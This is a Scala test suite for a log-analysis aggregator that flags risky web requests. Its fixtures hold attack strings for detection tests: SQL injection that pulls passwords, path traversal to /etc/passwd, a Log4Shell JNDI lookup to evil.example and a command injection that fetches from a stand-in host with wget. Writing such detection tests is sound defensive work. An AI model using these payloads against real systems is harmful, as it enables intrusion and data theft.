package logrisk

import logrisk.domain.LogEntry
import logrisk.pipeline.{Aggregator, RiskThresholds}
import java.time.Instant

class AggregatorSuite extends munit.FunSuite {

  private def entry(
    target: String,
    status: Int = 200,
    method: String = "GET",
    ip: String = "1.2.3.4",
    ua: String = "Mozilla/5.0",
    referer: String = "-"
  ): LogEntry =
    LogEntry(Instant.now(), ip, method, target.takeWhile(_ != '?'), target, status, 0L, referer, ua)

  private val secret = "test-secret"
  private val lowThresholds = RiskThresholds(http404 = 2, burst = 3, authFail = 1, scannerUnique404 = 2)

  private def reasons(entries: List[LogEntry], t: RiskThresholds = lowThresholds): Set[String] =
    Aggregator.aggregate(entries, secret, t)._4.map(_.reason).toSet

  test("hashIp is deterministic, 16 chars, and salt-sensitive") {
    val a = Aggregator.hashIp("8.8.8.8", secret)
    assertEquals(a.length, 16)
    assertEquals(a, Aggregator.hashIp("8.8.8.8", secret))
    assertNotEquals(a, Aggregator.hashIp("8.8.8.8", "other-secret"))
  }

  test("detects SQL injection") {
    assert(reasons(List(entry("/products?id=1 union select password from users"))).contains("SQL Injection attempt"))
  }

  test("detects path traversal") {
    assert(reasons(List(entry("/download?file=../../../etc/passwd"))).contains("Path traversal attempt"))
  }

  test("detects Log4Shell / JNDI in the User-Agent") {
    assert(reasons(List(entry("/", ua = "${jndi:ldap://evil.example/x}"))).contains("Log4Shell / JNDI injection attempt"))
  }

  test("detects command injection") {
    assert(reasons(List(entry("/ping?host=1.1.1.1;wget http://evil/x"))).contains("Command injection attempt"))
  }

  test("detects endpoint scanning from many distinct 404s") {
    val hits = (1 to 3).map(i => entry(s"/missing-$i", status = 404)).toList
    assert(reasons(hits).contains("Endpoint scanning"))
  }

  test("detects high 404 count") {
    val hits = (1 to 5).map(_ => entry("/same-missing", status = 404)).toList
    assert(reasons(hits).contains("High 404 count"))
  }

  test("clean traffic yields no risk events") {
    val clean = List(entry("/"), entry("/about"), entry("/contact"))
    assertEquals(reasons(clean), Set.empty[String])
  }

  test("empty input is handled") {
    val (top, status, agents, risks) = Aggregator.aggregate(Nil, secret)
    assert(top.isEmpty && status.isEmpty && agents.isEmpty && risks.isEmpty)
  }
}
